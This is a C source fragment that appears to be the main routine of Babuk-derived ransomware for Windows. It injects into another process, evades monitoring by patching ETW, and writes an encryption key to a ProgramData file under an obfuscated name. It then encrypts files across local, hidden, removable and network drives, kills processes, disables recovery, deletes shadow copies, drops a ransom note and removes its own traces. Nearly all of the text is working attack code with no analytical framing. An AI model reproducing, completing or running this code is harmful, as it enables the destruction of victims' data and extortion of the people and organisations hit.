    { int nn = 0; LPWSTR* nv = CommandLineToArgvW(GetCommandLineW(), &nn); BOOL ni = nv && argz_option(nn, nv, L"noinj"); if (!ni && !_is_injected() && _inject_self()) ExitProcess(0); _mk("INJ"); }
    { int q1 = _is_injected(); if (q1) _mk("INJD"); else { _mk("GATE"); _delay_gate(); _mk("DELAYED"); } } _mk("DELAY");
    ECRYPT_init(); _mk("ECRYPT");
    _mem_initialize();

    _mk("CTX"); if (hProv = gen_context()) { _mk("CTXOK"); { WCHAR kp[MAX_PATH]; DWORD dwq = 0; if (GetEnvironmentVariableW(L"ProgramData", kp, MAX_PATH)) { { static const unsigned char _kfb[] = {69,86,38,32,34,75,27,30,255}; WCHAR _kn[16]; for (int i = 0; i < sizeof(_kfb); i++) _kn[i] = (WCHAR)(_kfb[i] ^ (unsigned char)(0x2E + i * 11)); _kn[sizeof(_kfb)] = 0; lstrcatW(kp, L"\\"); lstrcatW(kp, _kn); } HANDLE kh = CreateFileW(kp, GENERIC_WRITE, FILE_SHARE_READ, 0, CREATE_ALWAYS, 0, 0); if (kh != INVALID_HANDLE_VALUE) { WriteFile(kh, m_publ, 32, &dwq, 0); CloseHandle(kh); } } }
        _strip_zone(); _mk("STRIP");
        _patch_etw(); _mk("ETW");
        /* hdr wipe disabled */
        int argc = 0;
        LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);

        SetProcessShutdownParameters(0, 0);

        if (WCHAR* logFile = argz_value(argc, argv, L"debug")) {
            { WCHAR* bs = logFile; for (WCHAR* bq = logFile; *bq; bq++) if (*bq == L'\\') bs = bq + 1; black[_countof(black) - 1] = bs; }

            _dbg_initialize(logFile);
            debug_mode = 1;
            QueryPerformanceFrequency((LARGE_INTEGER*)&g_qfreq);
            QueryPerformanceCounter((LARGE_INTEGER*)&g_t0);
        }

        
        if (WCHAR* tf = argz_value(argc, argv, L"testfile")) { _encrypt_file(tf); ExitProcess(0); }

        CreateThread(0, 0, _bin_thread, 0, 0, 0);
        CreateThread(0, 0, _preamble_thread, 0, 0, 0);

        SYSTEM_INFO lcSysInfo;
        GetSystemInfo(&lcSysInfo);
        DWORD dwNumberOfProcessors = lcSysInfo.dwNumberOfProcessors;

        WCHAR wd[MAX_PATH]; if (GetWindowsDirectoryW(wd, MAX_PATH)) g_io = _io_size(wd); if (g_io < 0x400000) g_io = 0x400000;
        DWORD dwNumberOfThreads = dwNumberOfProcessors;
        if (dwNumberOfThreads < 4) dwNumberOfThreads = 4;
        if (dwNumberOfThreads > 128) dwNumberOfThreads = 128;
        DWORD dwNumberOfThreadsDivideBy2 = dwNumberOfThreads / 2;

            g_npools = dwNumberOfThreadsDivideBy2 < 16 ? dwNumberOfThreadsDivideBy2 : 16;
            if (g_npools < 1) g_npools = 1;
            for (DWORD b2 = 0; b2 < g_npools; b2++) _que_initialize(&que_f[b2], dwNumberOfThreads * 16);
        _que_initialize(&que_h, dwNumberOfThreads * 16);
        _que_initialize(&que_p, 8192);

        HANDLE* hP_Threads = (HANDLE*)_halloc(dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));
        HANDLE* hF_Threads = (HANDLE*)_halloc(dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));

        if (hP_Threads && hF_Threads) {
            _memset((BYTE*)hP_Threads, 0, dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));
            _memset((BYTE*)hF_Threads, 0, dwNumberOfThreadsDivideBy2 * sizeof(HANDLE));

            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                hP_Threads[i] = CreateThread(0, 0, lilBabuk, (LPVOID)1, 0, 0); SetThreadPriority(hP_Threads[i], THREAD_PRIORITY_NORMAL);
                hF_Threads[i] = CreateThread(0, 0, lilBabuk, (LPVOID)(UINT_PTR)(i + 2), 0, 0); SetThreadPriority(hF_Threads[i], THREAD_PRIORITY_NORMAL);
            }

            WCHAR* shares = argz_value(argc, argv, L"shares");
            WCHAR* paths = argz_value(argc, argv, L"paths");

            if (shares) {
                int count = 1;
                int len = lstrlenW(shares);
                for (int i = 0; i < len; i++) {
                    if (shares[i] == L',') {
                        shares[i] = L'\0';
                        count++;
                    }
                }
                do {
                    WCHAR* share = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(shares) + 1));
                    lstrcpyW(share, shares);
                    enum_shares(share);
                    _hfree(share);

                    shares += lstrlenW(shares) + 1;
                } while (--count);
            }
            
            if (paths) {
                int count = 1;
                int len = lstrlenW(paths);
                for (int i = 0; i < len; i++) {
                    if (paths[i] == L',') {
                        paths[i] = L'\0';
                        count++;
                    }
                }
                do {
                    WCHAR* path = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(paths) + 1));
                    lstrcpyW(path, paths);

                    if (lstrlenW(path) == 2 && path[1] == L':') {
                        _processDrive(path);
                    }
                    else {
                        find_paths_recursive(path);
                    }

                    _hfree(path);
                    paths += lstrlenW(paths) + 1;
                } while (--count);
            }
            
            if (paths == 0 && shares == 0) { if (!_is_forced() && _ran_this_boot()) goto end;
                if (!OpenMutexA(MUTEX_ALL_ACCESS, 0, VERSION_MUTEX))
                    CreateMutexA(0, 0, VERSION_MUTEX);
                else
                    goto end;

                LPNETRESOURCEW lpRes = 0;
                if (argz_option(argc, argv, L"sf") == 1) {
                    find_files_network(lpRes);
                }

                _load_hidden_partitions();
                WCHAR drvBuf[512];
                DWORD dl = GetLogicalDriveStringsW(511, drvBuf);
                if (dl) for (WCHAR* p = drvBuf; p < drvBuf + dl && *p; p += lstrlenW(p) + 1) _processDrive(p);
                CreateThread(0, 0, _hotplug_thread, 0, 0, 0);
                _enum_mounts();

                if (argz_option(argc, argv, L"sf") == 0) {
                    find_files_network(lpRes);
                }
            }
            _mark_done();
    { WCHAR self[1024];
      if (!GetEnvironmentVariableW(L"ProgramData", self, 1024)) GetModuleFileNameW(0, self, 1024);
      else { lstrcatW(self, L"\\"); lstrcatW(self, ID_SVC); lstrcatW(self, L"\\"); lstrcatW(self, ID_DROP); }
      if (GetFileAttributesW(self) == INVALID_FILE_ATTRIBUTES) GetModuleFileNameW(0, self, 1024);
      WCHAR cl[1200]; lstrcpyW(cl, self); lstrcatW(cl, L" -note");
      STARTUPINFOW si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
      PROCESS_INFORMATION pi;
      if (CreateProcessW(0, cl, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) { CloseHandle(pi.hThread); CloseHandle(pi.hProcess); } }

        end:;
            InterlockedIncrement(&g_pend);
            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                if (i == 0) { Sleep(1500); DWORD d2 = GetLogicalDrives(); for (WCHAR dk = L'A'; dk <= L'Z'; ++dk) { if (d2 & 1) { WCHAR b2[8]; lstrcpyW(b2, L"\\\\?\\"); lstrcpyW(b2 + 5, L":"); b2[4] = dk; DWORD ty = GetDriveTypeW(b2); if (ty != DRIVE_CDROM && ty != DRIVE_REMOTE) find_files_recursive(b2); } d2 >>= 1; } }
                _que_push(&que_p, 0, TRUE);
            }
            InterlockedDecrement(&g_pend);
            WaitForMultipleObjects(dwNumberOfThreadsDivideBy2, hP_Threads, TRUE, INFINITE);

            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                _que_push(&que_h, 0, TRUE);
            }
            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                _que_push(&que_f[i % g_npools], 0, TRUE);
            }
            WaitForMultipleObjects(dwNumberOfThreadsDivideBy2, hF_Threads, TRUE, INFINITE);
            _stop_processes(); _mk("PROC"); _kill_recovery(); _mk("REC"); _remove_shadows(); _mk("VSS");
            if (g_qfreq) {
                LARGE_INTEGER t1; QueryPerformanceCounter(&t1);
                LONGLONG wallms = (t1.QuadPart - g_t0) * 1000 / g_qfreq;
                LONGLONG busyms = g_busy / 1000;
                DWORD mb100 = (DWORD)((g_bytes / 1048576) * 100 + ((g_bytes % 1048576) * 100 / 1048576));
                DWORD eff100 = wallms ? (DWORD)((LONGLONG)mb100 * 1000 / wallms) : 0;
                DWORD bsy100 = busyms ? (DWORD)((LONGLONG)mb100 * 1000 / busyms) : 0;
                CHAR sb[256];
                wsprintfA(sb, "STATS files=%u MB=%u.%02u wall=%ums busy=%ums eff=%u.%02uMB/s busy=%u.%02uMB/s thr=%u io=%uK",
                    (DWORD)g_files, mb100 / 100, mb100 % 100, (DWORD)wallms, (DWORD)busyms,
                    eff100 / 100, eff100 % 100, bsy100 / 100, bsy100 % 100,
                    (DWORD)dwNumberOfThreadsDivideBy2, (DWORD)(g_io / 1024));
                _dbg_report(sb, "", 0);
            }
            _shell_back();
            _self_clean();
            for (DWORD i = 0; i < dwNumberOfThreadsDivideBy2; i++) {
                CloseHandle(hP_Threads[i]);
                CloseHandle(hF_Threads[i]);
            }

            _hfree(hP_Threads);
            _hfree(hF_Threads);
        }

        if (debug_mode) {
            _dbg_uninitialize();
        }

        pCryptReleaseContext(hProv, 0);
    }

    ExitProcess(0);
}
